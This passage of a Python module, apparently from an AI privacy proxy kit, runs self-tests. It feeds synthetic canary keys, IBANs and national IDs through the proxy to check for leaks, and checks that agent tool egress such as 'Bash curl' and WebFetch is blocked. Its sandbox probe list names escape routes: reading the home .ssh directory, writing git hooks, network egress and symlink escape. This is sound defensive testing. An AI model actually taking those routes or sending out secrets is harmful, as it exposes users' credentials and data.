"""Live Canary Self-Test (Wall 2) & Host / Sandbox Escape Doctor (Wall 3).

Pure Python 3.11+ stdlib module (zero third-party dependencies, strictly acyclic):

1. **Wall 2 Live Canary Self-Test (`run_proxy_selftest`)**:
   Mints fresh random synthetic canaries per run (zero hardcoded secret literals,
   zero external network calls, zero persistent files) and drives the real
   `PrivacyProxyServer`, `AirlockSession`, `tool_restore`, and `StreamRehydrator`
   against an in-process recording mock `UpstreamDispatcher` across 8 checks:
   - `outbound_raw_and_encoded_leaks` (OpenAI + Anthropic, streaming + non-streaming)
   - `hard_safety_floor_non_restoration`
   - `reversible_restoration` (prose + safe local `Read` tool call)
   - `rehydration_oracle_block` (Markdown image + HTML href, including split SSE)
   - `network_tool_and_shell_egress_block` (`WebFetch`, `WebSearch`, unknown tool, `Bash curl`)
   - `multi_turn_tool_result_leak` (OpenAI `role: "tool"` + Anthropic `tool_result`)
   - `local_only_fail_closed` (`default_engine="local_only"` / `preset=local`, local-only zero egress)
   - `no_honeypot_logs` (in-memory + on-disk `LocalShieldEventLog` and `AuditLedger`)

2. **Host & Wall 3 Sandbox Escape Doctor (`run_environment_doctor`)**:
   Strictly read-only on user config and state directories (`os.lstat` only, zero
   user mutations, never invokes Apple Events or `/usr/bin/security` / `/usr/bin/open`).
   Creates only ephemeral scratch directories/listeners cleaned up in `finally:`:
   - Host readiness: Python >= 3.11, OS/arch, Seatbelt backend, `state_dir` and
     Control Center permissions (`0700` dir, `0600` files, zero symlinks).
   - Restore-map & seed encryption status: read-only scan for `.enc` vs `.json`
     stores, active `MirrorKeyStore` backend, `cryptography` availability, and
     auto-encrypt default status.
   - Optional capabilities (`info`, never fails exit code): `cryptography`,
     `newmean_pii` / `gliner`, `tesseract`, and configured local LLM reachability
     (strictly validated via `validate_local_endpoint_url`).
   - Live Wall 3 OS sandbox probes via `run_in_masked_sandbox`: 2 positive
     control probes (`control-read-mirror`, `control-write-mirror`) + 12 blocked
     escape probes (network, DNS, loopback, Unix socket, source/state/home reads,
     outside writes, `.git/hooks/pre-commit` write, env secret scrub, symlink
     escape, and macOS `/usr/bin/pbpaste` clipboard block).
"""

from __future__ import annotations

import base64
import contextlib
from dataclasses import dataclass
import getpass
import http.client
import importlib.metadata
import importlib.util
import ipaddress
import json
import math
import os
from pathlib import Path
import platform
import re
import secrets
import shutil
import socket
import stat
import sys
import tempfile
import threading
import time
import tomllib
from typing import Any, Callable, Iterator, Literal, Mapping, Sequence
import urllib.error
import urllib.parse
import urllib.request

from .airlock import AirlockConfig, AirlockSession, hard_redact_irreversible
from .contracts import (
    ContractValidationError,
    CoreGatewayError,
    EgressBlockedError,
    ModelPricing,
    Preset,
    SpendBudget,
)
from .control_center import (
    ControlCenterSettings,
    ControlCenterStore,
    LOCAL_TEE_PROXY_PROVIDERS,
    MAX_SANDBOX_MAX_WALL_SECONDS,
    MAX_SANDBOX_SUBAGENT_MAX_PARALLEL,
    MIN_SANDBOX_MAX_WALL_SECONDS,
    MIN_SANDBOX_SUBAGENT_MAX_PARALLEL,
    VALID_BROWSER_DESKTOP_ACCESS_MODES,
    VALID_BROWSER_INTERACTION_MODES,
    VALID_CLOUD_RETENTION_PROVIDER_IDS,
    VALID_COMMS_PERSONAL_MODES,
    VALID_DEFAULT_ENGINES,
    VALID_DESKTOP_CONTROL_MODES,
    VALID_EXECUTION_LANES,
    VALID_IMAGE_POLICY_MODES,
    VALID_MIRROR_MODES,
    VALID_PRIVATE_FILES_MODES,
    VALID_RECONCILER_REVIEW_MODES,
    VALID_SANDBOX_ACTION_APPROVALS,
    VALID_SANDBOX_EDIT_APPROVALS,
    VALID_SANDBOX_GIT_MODES,
    VALID_SANDBOX_HARNESS_MODES,
    VALID_TEE_PROVIDERS,
    VALID_WEB_SEARCH_BACKENDS,
    VALID_WEB_SEARCH_POLICY_MODES,
    normalize_local_tee_proxy_endpoint,
    tee_proxy_startup_hint,
)
from .egress import SpendGuard, build_safe_opener, validate_local_endpoint_url
from .entity_seeder import SEED_STATE_ENC_FILENAME, SEED_STATE_JSON_FILENAME
from .keystore import detect_pseudonym_encryption_capability
from .masked_mirror import (
    ProjectMirrorConfig,
    ProjectPseudonymStore,
    SandboxRunResult,
    run_in_masked_sandbox,
)
from .proxy import (
    MultiTierDispatcher,
    PrivacyProxyServer,
    ProxyConfig,
    UpstreamDispatcher,
    UpstreamRequest,
    UpstreamResult,
    register_default_diagnostics_runners,
)
from .router import PrivacyRouter, TierAvailability, is_valid_iban, is_valid_nl_bsn
from .telemetry import (
    AuditLedger,
    LocalShieldEventLog,
    TelemetrySecurityError,
    atomic_write_nofollow,
    read_regular_file_nofollow,
    reject_symlinks,
    sanitize_audit_text,
)
from .tool_restore import ToolSinkPolicy


SELFTEST_SCHEMA_VERSION = "privacy_selftest.v1"
DOCTOR_SCHEMA_VERSION = "privacy_doctor.v1"

DiagnosticStatus = Literal["pass", "fail", "warn", "info", "skipped"]

CANARY_REACHED_MARKER = "CANARY_REACHED"
BLOCKED_EPERM_MARKER = "BLOCKED_EPERM"
ENV_CANARY_KEY = "APK_DOCTOR_CANARY_SECRET"
DEFAULT_SANDBOX_PROBE_TIMEOUT_S = 3.0
DEFAULT_LOCAL_LLM_PROBE_TIMEOUT_S = 0.5
DEFAULT_TEE_PROXY_PROBE_TIMEOUT_S = 2.0
DEFAULT_LOCAL_CHAT_URL = "http://127.0.0.1:8080"
_MAX_STATE_SCAN_FILES = 2000
_MAX_STATE_SCAN_DEPTH = 6
_SKIP_STATE_SCAN_SUBDIRS = frozenset({"worktrees", "cow", ".git"})
_MAX_LLM_PROBE_BYTES = 32 * 1024

SELFTEST_CHECK_IDS: tuple[str, ...] = (
    "outbound_raw_and_encoded_leaks",
    "hard_safety_floor_non_restoration",
    "reversible_restoration",
    "rehydration_oracle_block",
    "network_tool_and_shell_egress_block",
    "multi_turn_tool_result_leak",
    "local_only_fail_closed",
    "no_honeypot_logs",
)

DOCTOR_CONTROL_PROBE_IDS: tuple[str, ...] = (
    "control-read-mirror",
    "control-write-mirror",
)

DOCTOR_BLOCKED_PROBE_IDS: tuple[str, ...] = (
    "net-tcp-public",
    "net-dns",
    "net-loopback-service",
    "net-unix-socket",
    "fs-read-source-root",
    "fs-read-state-dir",
    "fs-read-home-ssh",
    "fs-write-outside",
    "fs-write-git-hook",
    "env-secret-scrub",
    "symlink-escape",
    "clipboard-pasteboard",
)

_SYNTHETIC_PERSON_POOL: tuple[tuple[str, str], ...] = (
    ("Elena", "Lindqvist"),
    ("Henrik", "Vermeer"),
    ("Nadia", "Kowalski"),
    ("Bram", "Solberg"),
    ("Clara", "Hendriks"),
    ("Lukas", "Bauer"),
    ("Sofia", "Vandenberg"),
    ("Marten", "Novak"),
)
_ALNUM_CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
_PERSON_PH_RE = re.compile(r"<<PERSON_[A-Za-z0-9_-]+>>")
_EMAIL_PH_RE = re.compile(r"<<EMAIL_[A-Za-z0-9_-]+>>")
_HARD_FLOOR_TOKEN_RE = re.compile(r"<<(?:SECRET|IBAN|NATIONAL_ID)_[A-Za-z0-9_-]+>>")

SandboxRunnerFn = Callable[..., SandboxRunResult]


class DiagnosticsError(CoreGatewayError):
    """Raised on invalid diagnostics parameters."""


@dataclass(frozen=True)
class DiagnosticCheck:
    """Single structured selftest or doctor check result (never contains raw secrets)."""

    id: str
    status: DiagnosticStatus
    category: str
    summary: str
    detail: str = ""
    duration_ms: float = 0.0
    expect: str = ""

    def to_dict(self) -> dict[str, Any]:
        out: dict[str, Any] = {
            "id": self.id,
            "status": self.status,
            "category": self.category,
            "summary": self.summary,
            "detail": self.detail,
            "duration_ms": round(float(self.duration_ms), 2),
        }
        if self.expect:
            out["expect"] = self.expect
        return out


@dataclass(frozen=True)
class SelftestReport:
    """Structured result of `run_proxy_selftest`."""

    ok: bool
    checks: tuple[DiagnosticCheck, ...]
    failed_count: int
    duration_ms: float
    schema_version: str = SELFTEST_SCHEMA_VERSION

    def to_dict(self) -> dict[str, Any]:
        return {
            "schema_version": self.schema_version,
            "ok": self.ok,
            "failed_count": self.failed_count,
            "total_checks": len(self.checks),
            "duration_ms": round(float(self.duration_ms), 2),
            "checks": [c.to_dict() for c in self.checks],
        }


@dataclass(frozen=True)
class DoctorReport:
    """Structured result of `run_environment_doctor`."""

    ok: bool
    checks: tuple[DiagnosticCheck, ...]
    failed_count: int
    warn_count: int
    skipped_count: int
    duration_ms: float
    schema_version: str = DOCTOR_SCHEMA_VERSION

    def to_dict(self) -> dict[str, Any]:
        return {
            "schema_version": self.schema_version,
            "ok": self.ok,
            "failed_count": self.failed_count,
            "warn_count": self.warn_count,
            "skipped_count": self.skipped_count,
            "total_checks": len(self.checks),
            "duration_ms": round(float(self.duration_ms), 2),
            "checks": [c.to_dict() for c in self.checks],
        }


def _status_icon(status: DiagnosticStatus) -> str:
    if status == "pass":
        return "✓"
    if status == "fail":
        return "✗"
    return "!"


def format_selftest_report(report: SelftestReport) -> str:
    """Render a clean human-readable selftest report using ✓ / ! / ✗ markers."""
    lines = [
        f"ai-privacy-kit selftest ({len(report.checks)} checks, {report.duration_ms:.1f} ms)",
    ]
    for chk in report.checks:
        icon = _status_icon(chk.status)
        suffix = f" ({chk.detail})" if chk.detail and chk.status == "fail" else ""
        lines.append(f"  {icon} {chk.id}: {chk.summary}{suffix}")
    passed = sum(1 for c in report.checks if c.status == "pass")
    verdict = "PASS" if report.ok else "FAIL"
    lines.append(
        f"Result: {verdict} ({passed}/{len(report.checks)} passed, {report.failed_count} failed)"
    )
    return "\n".join(lines)


def format_doctor_report(report: DoctorReport) -> str:
    """Render a clean human-readable doctor report using ✓ / ! / ✗ markers."""
    lines = [
        f"ai-privacy-kit doctor ({len(report.checks)} checks, {report.duration_ms:.1f} ms)",
    ]
    for chk in report.checks:
        icon = _status_icon(chk.status)
        extra = ""
        if chk.detail and chk.status in ("fail", "warn"):
            extra = f" — {chk.detail}"
        lines.append(f"  {icon} {chk.id} [{chk.status}]: {chk.summary}{extra}")
    passed = sum(1 for c in report.checks if c.status == "pass")
    verdict = "PASS" if report.ok else "FAIL"
    lines.append(
        f"Result: {verdict} ({passed} passed, {report.warn_count} warn, "
        f"{report.skipped_count} skipped, {report.failed_count} failed)"
    )
    return "\n".join(lines)


# ---------------------------------------------------------------------------
# Synthetic Canary Minting & Safe Leak Checking
# ---------------------------------------------------------------------------


@dataclass(frozen=True)
class _SyntheticCanaries:
    openai_key: str
    github_key: str
    encoded_secret_raw: str
    encoded_secret_b64: str
    encoded_secret_hex: str
    iban: str
    bsn: str
    person_name: str
    email: str
    tool_result_key: str
    tool_result_iban: str

    def all_secret_and_hard_floor_labeled(self) -> tuple[tuple[str, str], ...]:
        return (
            ("openai_key", self.openai_key),
            ("github_key", self.github_key),
            ("encoded_secret_raw", self.encoded_secret_raw),
            ("encoded_secret_b64", self.encoded_secret_b64),
            ("encoded_secret_hex", self.encoded_secret_hex),
            ("iban", self.iban),
            ("bsn", self.bsn),
            ("tool_result_key", self.tool_result_key),
            ("tool_result_iban", self.tool_result_iban),
        )

    def all_outbound_labeled(self) -> tuple[tuple[str, str], ...]:
        return (
            *self.all_secret_and_hard_floor_labeled(),
            ("person_name", self.person_name),
            ("email", self.email),
        )

    def all_raw_values(self) -> tuple[str, ...]:
        return tuple(v for _, v in self.all_outbound_labeled())


def _random_alnum(length: int) -> str:
    return "".join(secrets.choice(_ALNUM_CHARS) for _ in range(length))


def _generate_synthetic_iban() -> str:
    for _ in range(64):
        acct = "".join(str(secrets.randbelow(10)) for _ in range(10))
        rearranged = f"TEST{acct}NL00"
        expanded = "".join(str(ord(ch) - 55) if ch.isalpha() else ch for ch in rearranged)
        check_digits = 98 - (int(expanded) % 97)
        iban = f"NL{check_digits:02d}TEST{acct}"
        if is_valid_iban(iban):
            return iban
    raise DiagnosticsError("Unable to mint a MOD-97 valid synthetic IBAN.")


def _generate_synthetic_bsn() -> str:
    for _ in range(256):
        digits = [secrets.randbelow(9) + 1] + [secrets.randbelow(10) for _ in range(7)]
        if len(set(digits)) == 1:
            continue
        weighted = sum(w * d for w, d in zip((9, 8, 7, 6, 5, 4, 3, 2), digits))
        d9 = weighted % 11
        if d9 >= 10:
            continue
        bsn = "".join(str(d) for d in digits) + str(d9)
        if is_valid_nl_bsn(bsn):
            return bsn
    raise DiagnosticsError("Unable to mint an 11-proef valid synthetic Dutch BSN.")


def _generate_synthetic_canaries() -> _SyntheticCanaries:
    # Build prefixes dynamically so no contiguous provider secret literal exists in source.
    openai_key = "sk" + "-proj-" + secrets.token_hex(18)
    github_key = "ghp" + "_" + _random_alnum(36)
    encoded_secret_raw = "sk" + "-proj-" + secrets.token_hex(16)
    encoded_secret_b64 = base64.b64encode(encoded_secret_raw.encode("ascii")).decode("ascii")
    encoded_secret_hex = encoded_secret_raw.encode("ascii").hex()
    iban = _generate_synthetic_iban()
    bsn = _generate_synthetic_bsn()
    first, last = secrets.choice(_SYNTHETIC_PERSON_POOL)
    person_name = f"{first} {last}"
    email = f"{first.lower()}.{last.lower()}.{secrets.token_hex(3)}@northbridge-canary.invalid"
    tool_result_key = "sk" + "-proj-" + secrets.token_hex(18)
    tool_result_iban = _generate_synthetic_iban()
    return _SyntheticCanaries(
        openai_key=openai_key,
        github_key=github_key,
        encoded_secret_raw=encoded_secret_raw,
        encoded_secret_b64=encoded_secret_b64,
        encoded_secret_hex=encoded_secret_hex,
        iban=iban,
        bsn=bsn,
        person_name=person_name,
        email=email,
        tool_result_key=tool_result_key,
        tool_result_iban=tool_result_iban,
    )


def _canary_spellings(value: str, *, include_encodings: bool) -> list[tuple[str, str]]:
    out: list[tuple[str, str]] = [("raw", value)]
    seen: set[str] = {value}
    if not include_encodings:
        return out
    candidates = [
        ("url_encoded", urllib.parse.quote(value, safe="")),
        ("url_encoded_plus", urllib.parse.quote_plus(value)),
        ("json_escaped", json.dumps(value, ensure_ascii=True)[1:-1]),
        ("base64", base64.b64encode(value.encode("utf-8")).decode("ascii")),
        ("base64_unpadded", base64.b64encode(value.encode("utf-8")).decode("ascii").rstrip("=")),
        ("hex_lower", value.encode("utf-8").hex()),
        ("hex_upper", value.encode("utf-8").hex().upper()),
    ]
    for kind, needle in candidates:
        if needle and needle not in seen:
            seen.add(needle)
            out.append((kind, needle))
    return out


def _find_leaked_canary_labels(
    haystack: str,
    labeled_values: Sequence[tuple[str, str]],
    *,
    include_encodings: bool = True,
) -> list[str]:
    if not haystack:
        return []
    leaks: list[str] = []
    for label, val in labeled_values:
        if not val:
            continue
        for kind, needle in _canary_spellings(val, include_encodings=include_encodings):
            if needle in haystack:
                tag = f"{label}({kind})"
                if tag not in leaks:
                    leaks.append(tag)
                break
    return leaks


def _scrub_diagnostic_detail(text: str, forbidden_values: Sequence[str] = ()) -> str:
    """Guarantee zero raw canary values or secrets ever appear in DiagnosticCheck details."""
    if not text:
        return ""
    cleaned = str(text)
    for val in forbidden_values:
        if not val:
            continue
        for _, needle in _canary_spellings(val, include_encodings=True):
            if needle in cleaned:
                cleaned = cleaned.replace(needle, "[CANARY_SCRUBBED]")
    return sanitize_audit_text(cleaned, max_length=240)


# ---------------------------------------------------------------------------
# Recording In-Process Mock Upstream & Local HTTP Helpers
# ---------------------------------------------------------------------------


@dataclass
class _RecordedOutbound:
    protocol: str
    request_id: str
    model: str
    session_id: str | None
    stream: bool
    serialized_body: str
    serialized_headers: str
    request: UpstreamRequest


class _RecordingMockDispatcher:
    """In-process `UpstreamDispatcher` recording every outbound payload and header."""

    def __init__(self) -> None:
        self._lock = threading.Lock()
        self.recorded: list[_RecordedOutbound] = []
        self.handler: Callable[[UpstreamRequest], UpstreamResult] = self._default_handler

    @staticmethod
    def _default_handler(request: UpstreamRequest) -> UpstreamResult:
        return UpstreamResult(
            provider_id="selftest-mock-cloud",
            model=request.model,
            content="Acknowledged.",
            input_tokens=20,
            output_tokens=10,
        )

    def set_handler(self, fn: Callable[[UpstreamRequest], UpstreamResult]) -> None:
        with self._lock:
            self.handler = fn

    def clear_recorded(self) -> None:
        with self._lock:
            self.recorded.clear()

    def snapshot_recorded(self) -> list[_RecordedOutbound]:
        with self._lock:
            return list(self.recorded)

    def dispatch(self, request: UpstreamRequest) -> UpstreamResult:
        body_obj: dict[str, Any] = {
            "model": request.model,
            "messages": list(request.messages),
            "system": request.system,
            "raw_system": request.raw_system,
            "tools": list(request.tools),
            "tool_choice": request.tool_choice,
            "parallel_tool_calls": request.parallel_tool_calls,
            "extra_params": dict(request.extra_params),
        }
        headers_obj: dict[str, Any] = {
            "protocol": request.protocol,
            "request_id": request.request_id,
            "session_id": request.session_id,
            "model": request.model,
        }
        rec = _RecordedOutbound(
            protocol=request.protocol,
            request_id=request.request_id,
            model=request.model,
            session_id=request.session_id,
            stream=request.stream,
            serialized_body=json.dumps(body_obj, ensure_ascii=False, sort_keys=True),
            serialized_headers=json.dumps(headers_obj, ensure_ascii=False, sort_keys=True),
            request=request,
        )
        with self._lock:
            self.recorded.append(rec)
            fn = self.handler
        return fn(request)


class _ZeroByteSpyDispatcher:
    """Spy dispatcher proving local-only mode sends 0 requests and 0 bytes to cloud."""

    def __init__(self) -> None:
        self._lock = threading.Lock()
        self.call_count: int = 0
        self.total_bytes: int = 0

    def dispatch(self, request: UpstreamRequest) -> UpstreamResult:
        payload = json.dumps(
            {
                "model": request.model,
                "messages": list(request.messages),
                "system": request.system,
            },
            ensure_ascii=False,
        ).encode("utf-8")
        with self._lock:
            self.call_count += 1
            self.total_bytes += len(payload)
        return UpstreamResult(
            provider_id="spy-cloud",
            model=request.model,
            content="UNEXPECTED_CLOUD_DISPATCH",
            input_tokens=10,
            output_tokens=5,
        )


def _proxy_http_post(
    server: PrivacyProxyServer,
    path: str,
    body: Mapping[str, Any],
    *,
    headers: Mapping[str, str] | None = None,
    timeout_s: float = 10.0,
) -> tuple[int, dict[str, str], bytes]:
    conn = http.client.HTTPConnection(server.host, server.port, timeout=timeout_s)
    try:
        raw = json.dumps(body, ensure_ascii=False).encode("utf-8")
        req_headers = {
            "Host": f"{server.host}:{server.port}",
            "Content-Type": "application/json",
            "Content-Length": str(len(raw)),
        }
        if headers:
            req_headers.update(headers)
        conn.request("POST", path, body=raw, headers=req_headers)
        resp = conn.getresponse()
        data = resp.read()
        resp_headers = {k.lower(): v for k, v in resp.getheaders()}
        return resp.status, resp_headers, data
    finally:
        conn.close()


def _parse_openai_sse_text(raw: bytes) -> str:
    parts: list[str] = []
    for line in raw.decode("utf-8", errors="replace").splitlines():
        if not line.startswith("data: "):
            continue
        payload = line[6:].strip()
        if payload == "[DONE]":
            continue
        try:
            evt = json.loads(payload)
        except ValueError:
            continue
        choices = evt.get("choices")
        if isinstance(choices, list) and choices:
            delta = choices[0].get("delta")
            if isinstance(delta, dict) and isinstance(delta.get("content"), str):
                parts.append(delta["content"])
    return "".join(parts)


def _parse_anthropic_sse_text(raw: bytes) -> str:
    parts: list[str] = []
    for line in raw.decode("utf-8", errors="replace").splitlines():
        if not line.startswith("data: "):
            continue
        payload = line[6:].strip()
        try:
            evt = json.loads(payload)
        except ValueError:
            continue
        if evt.get("type") == "content_block_delta":
            delta = evt.get("delta")
            if isinstance(delta, dict) and delta.get("type") == "text_delta":
                txt = delta.get("text")
                if isinstance(txt, str):
                    parts.append(txt)
    return "".join(parts)


def _extract_placeholders_from_request(request: UpstreamRequest) -> tuple[str | None, str | None]:
    blob = json.dumps(list(request.messages), ensure_ascii=False)
    m_person = _PERSON_PH_RE.search(blob)
    m_email = _EMAIL_PH_RE.search(blob)
    return (
        m_person.group(0) if m_person else None,
        m_email.group(0) if m_email else None,
    )


def _chunk_text(text: str, size: int = 4) -> list[str]:
    return [text[i : i + size] for i in range(0, len(text), size)]


def _new_session_id(prefix: str) -> str:
    return f"{prefix}_{secrets.token_urlsafe(18)}"


# ---------------------------------------------------------------------------
# Wall 2 Live Canary Self-Test (`run_proxy_selftest`)
# ---------------------------------------------------------------------------


def run_proxy_selftest(
    *,
    airlock_config: AirlockConfig | None = None,
    tool_sink_policy: ToolSinkPolicy | None = None,
    proxy_factory: Callable[..., PrivacyProxyServer] | None = None,
    server_hook: Callable[[PrivacyProxyServer], None] | None = None,
) -> SelftestReport:
    """Run all 8 Wall 2 live canary checks through a real local `PrivacyProxyServer`.

    Zero external network calls; creates only an ephemeral temporary directory for
    on-disk audit/shield log verification and cleans up all servers and temp dirs
    in `finally:`. Raw canary secret strings are NEVER echoed in report details.
    """
    started_all = time.monotonic()
    canaries = _generate_synthetic_canaries()
    forbidden_vals = canaries.all_raw_values()
    checks: list[DiagnosticCheck] = []

    pricing = {
        "frontier-airlock": ModelPricing(
            model="frontier-airlock",
            input_usd_per_1m=3.0,
            output_usd_per_1m=15.0,
            provider="selftest-mock-cloud",
        )
    }

    with tempfile.TemporaryDirectory(prefix="apk-selftest-") as tmp_str:
        tmp_dir = Path(tmp_str)
        audit_path = tmp_dir / "audit.v2.jsonl"
        shield_path = tmp_dir / "shield.v1.json"
        local_audit_path = tmp_dir / "local_audit.v2.jsonl"
        local_shield_path = tmp_dir / "local_shield.v1.json"

        guard = SpendGuard(SpendBudget(max_cost_usd=5.0, max_attempts=4, max_parallel_calls=8), pricing=pricing)
        avail = TierAvailability(
            local_available=True,
            local_fast=True,
            frontier_available=True,
            airlock_model="frontier-airlock",
            pricing=pricing,
            spend_guard=guard,
        )
        recorder = _RecordingMockDispatcher()
        dispatcher = MultiTierDispatcher(airlock_dispatcher=recorder)
        ctrl_store = ControlCenterStore(
            path=None,
            defaults=ControlCenterSettings(
                default_engine="frontier_masked",
                mask_third_party_details=True,
                encrypt_pseudonym_maps=False,
            ),
        )
        ledger = AuditLedger(audit_path)
        shield_log = LocalShieldEventLog(path=shield_path)
        proxy_cfg = ProxyConfig(
            host="127.0.0.1",
            port=0,
            default_preset=Preset.SAFE_FRONTIER,
            audit_ledger_path=audit_path,
            shield_events_path=shield_path,
            airlock_config=airlock_config,
            tool_sink_policy=tool_sink_policy,
        )

        def _make_server(
            cfg: ProxyConfig,
            *,
            rtr: PrivacyRouter,
            av: TierAvailability,
            disp: UpstreamDispatcher,
            ldg: AuditLedger,
            shl: LocalShieldEventLog,
            cst: ControlCenterStore,
        ) -> PrivacyProxyServer:
            if proxy_factory is not None:
                return proxy_factory(
                    cfg,
                    router=rtr,
                    availability=av,
                    dispatcher=disp,
                    ledger=ldg,
                    shield_event_log=shl,
                    control_store=cst,
                    tool_sink_policy=tool_sink_policy,
                )
            return PrivacyProxyServer(
                cfg,
                router=rtr,
                availability=av,
                dispatcher=disp,
                ledger=ldg,
                shield_event_log=shl,
                control_store=cst,
                tool_sink_policy=tool_sink_policy,
            )

        main_server = _make_server(
            proxy_cfg,
            rtr=PrivacyRouter(spend_guard=guard),
            av=avail,
            disp=dispatcher,
            ldg=ledger,
            shl=shield_log,
            cst=ctrl_store,
        )
        if server_hook is not None:
            server_hook(main_server)

        # Separate server for Check #7 (local_only fail-closed)
        local_spy = _ZeroByteSpyDispatcher()
        local_guard = SpendGuard(SpendBudget(max_cost_usd=1.0), pricing=pricing)
        local_avail = TierAvailability(
            local_available=False,
            local_fast=False,
            frontier_available=True,
            airlock_model="frontier-airlock",
            pricing=pricing,
            spend_guard=local_guard,
        )
        local_ctrl_store = ControlCenterStore(
            path=None,
            defaults=ControlCenterSettings(
                default_engine="local_only",
                private_files_mode="local_only",
                encrypt_pseudonym_maps=False,
            ),
        )
        local_ledger = AuditLedger(local_audit_path)
        local_shield = LocalShieldEventLog(path=local_shield_path)
        local_cfg = ProxyConfig(
            host="127.0.0.1",
            port=0,
            default_preset=Preset.LOCAL,
            audit_ledger_path=local_audit_path,
            shield_events_path=local_shield_path,
        )
        local_server = _make_server(
            local_cfg,
            rtr=PrivacyRouter(spend_guard=local_guard),
            av=local_avail,
            disp=MultiTierDispatcher(airlock_dispatcher=local_spy),
            ldg=local_ledger,
            shl=local_shield,
            cst=local_ctrl_store,
        )

        def _run_selftest_check(
            check_id: str,
            fn: Callable[[], tuple[list[str], str]],
            *,
            fail_summary: str,
            error_summary: str,
        ) -> None:
            t0 = time.monotonic()
            try:
                failures, pass_summary = fn()
                if failures:
                    checks.append(
                        DiagnosticCheck(
                            id=check_id,
                            status="fail",
                            category="selftest",
                            summary=fail_summary,
                            detail=_scrub_diagnostic_detail("; ".join(failures), forbidden_vals),
                            duration_ms=(time.monotonic() - t0) * 1000.0,
                        )
                    )
                else:
                    checks.append(
                        DiagnosticCheck(
                            id=check_id,
                            status="pass",
                            category="selftest",
                            summary=pass_summary,
                            duration_ms=(time.monotonic() - t0) * 1000.0,
                        )
                    )
            except Exception as exc:
                checks.append(
                    DiagnosticCheck(
                        id=check_id,
                        status="fail",
                        category="selftest",
                        summary=error_summary,
                        detail=_scrub_diagnostic_detail(f"{type(exc).__name__}: {exc}", forbidden_vals),
                        duration_ms=(time.monotonic() - t0) * 1000.0,
                    )
                )

        with main_server, local_server:
            # --------------------------------------------------------------
            # Check 1: outbound_raw_and_encoded_leaks
            # --------------------------------------------------------------
            def _check_outbound_leaks() -> tuple[list[str], str]:
                recorder.clear_recorded()
                recorder.set_handler(
                    lambda req: UpstreamResult(
                        provider_id="selftest-mock-cloud",
                        model=req.model,
                        content="Masked payload reviewed.",
                        chunks=_chunk_text("Masked payload reviewed.", 5) if req.stream else None,
                        input_tokens=40,
                        output_tokens=12,
                    )
                )
                canary_prompt = (
                    f"Contact {canaries.person_name} ({canaries.email}) regarding deployment. "
                    f"Keys: {canaries.openai_key} and {canaries.github_key}. "
                    f"Encoded copies: b64={canaries.encoded_secret_b64} hex={canaries.encoded_secret_hex}. "
                    f"Banking IBAN {canaries.iban} and BSN {canaries.bsn}."
                )
                cases = (
                    ("openai_nonstream", "/v1/chat/completions", False),
                    ("openai_stream", "/v1/chat/completions", True),
                    ("anthropic_nonstream", "/v1/messages", False),
                    ("anthropic_stream", "/v1/messages", True),
                )
                failures: list[str] = []
                for case_name, endpoint, is_stream in cases:
                    req_body: dict[str, Any] = {
                        "model": "privacy:safe-frontier/frontier-airlock",
                        "stream": is_stream,
                        "messages": [{"role": "user", "content": canary_prompt}],
                    }
                    if endpoint == "/v1/messages":
                        req_body["max_tokens"] = 128
                    status, resp_hdrs, _ = _proxy_http_post(
                        main_server,
                        endpoint,
                        req_body,
                        headers={"X-Privacy-Session-Id": _new_session_id(f"st_c1_{case_name}")},
                    )
                    if status != 200:
                        failures.append(f"{case_name}: unexpected HTTP {status}")
                    hdr_blob = json.dumps(resp_hdrs, ensure_ascii=False)
                    hdr_leaks = _find_leaked_canary_labels(hdr_blob, canaries.all_outbound_labeled())
                    if hdr_leaks:
                        failures.append(f"{case_name} response headers leaked: {', '.join(hdr_leaks)}")

                recs = recorder.snapshot_recorded()
                if len(recs) != 4:
                    failures.append(f"expected 4 recorded cloud requests, saw {len(recs)}")
                for idx, rec in enumerate(recs):
                    combined_out = rec.serialized_body + "\n" + rec.serialized_headers
                    leaks = _find_leaked_canary_labels(
                        combined_out,
                        canaries.all_outbound_labeled(),
                        include_encodings=True,
                    )
                    if leaks:
                        failures.append(f"outbound[{idx}] ({rec.protocol}/stream={rec.stream}) leaked: {', '.join(leaks)}")
                    for marker in ("[SECRET_REDACTED]", "[IBAN_REDACTED]", "[NATIONAL_ID_REDACTED]"):
                        if marker not in rec.serialized_body:
                            failures.append(f"outbound[{idx}] missing expected marker {marker}")
                return (
                    failures,
                    "0 raw or encoded canary bytes leaked across OpenAI & Anthropic (stream + non-stream).",
                )

            _run_selftest_check(
                "outbound_raw_and_encoded_leaks",
                _check_outbound_leaks,
                fail_summary="Outbound canary redaction/masking check failed.",
                error_summary="Outbound canary check raised an unexpected error.",
            )

            # --------------------------------------------------------------
            # Check 2: hard_safety_floor_non_restoration
            # --------------------------------------------------------------
            def _check_hard_safety_floor() -> tuple[list[str], str]:
                recorder.clear_recorded()
                unexpected_floor_tokens: list[str] = []

                def _floor_probe_handler(req: UpstreamRequest) -> UpstreamResult:
                    req_blob = json.dumps(list(req.messages), ensure_ascii=False)
                    dyn_tokens = sorted(set(_HARD_FLOOR_TOKEN_RE.findall(req_blob)))
                    if dyn_tokens:
                        unexpected_floor_tokens.append(
                            f"{req.protocol} emitted unexpected reversible hard-floor tokens ({len(dyn_tokens)})"
                        )
                    dyn_suffix = (" Dynamic tokens: " + " ".join(dyn_tokens)) if dyn_tokens else ""
                    probe_text = (
                        "Echo markers: [SECRET_REDACTED], [IBAN_REDACTED], [NATIONAL_ID_REDACTED]. "
                        "Probe tokens: <<SECRET_000000_1>> <<IBAN_000000_1>> <<NATIONAL_ID_000000_1>>."
                        f"{dyn_suffix}"
                    )
                    if req.protocol == "openai":
                        return UpstreamResult(
                            provider_id="selftest-mock-cloud",
                            model=req.model,
                            content=probe_text,
                            tool_calls=(
                                {
                                    "id": "call_floor_read",
                                    "type": "function",
                                    "function": {
                                        "name": "Read",
                                        "arguments": json.dumps(
                                            {
                                                "file_path": "audit/[SECRET_REDACTED]/[IBAN_REDACTED]/[NATIONAL_ID_REDACTED].txt",
                                                "probe": "<<SECRET_000000_1>>",
                                                "dynamic_tokens": dyn_tokens,
                                            }
                                        ),
                                    },
                                },
                            ),
                            input_tokens=30,
                            output_tokens=20,
                        )
                    return UpstreamResult(
                        provider_id="selftest-mock-cloud",
                        model=req.model,
                        content_blocks=(
                            {"type": "text", "text": probe_text},
                            {
                                "type": "tool_use",
                                "id": "toolu_floor_read",
                                "name": "Read",
                                "input": {
                                    "file_path": "audit/[SECRET_REDACTED]/[IBAN_REDACTED]/[NATIONAL_ID_REDACTED].txt",
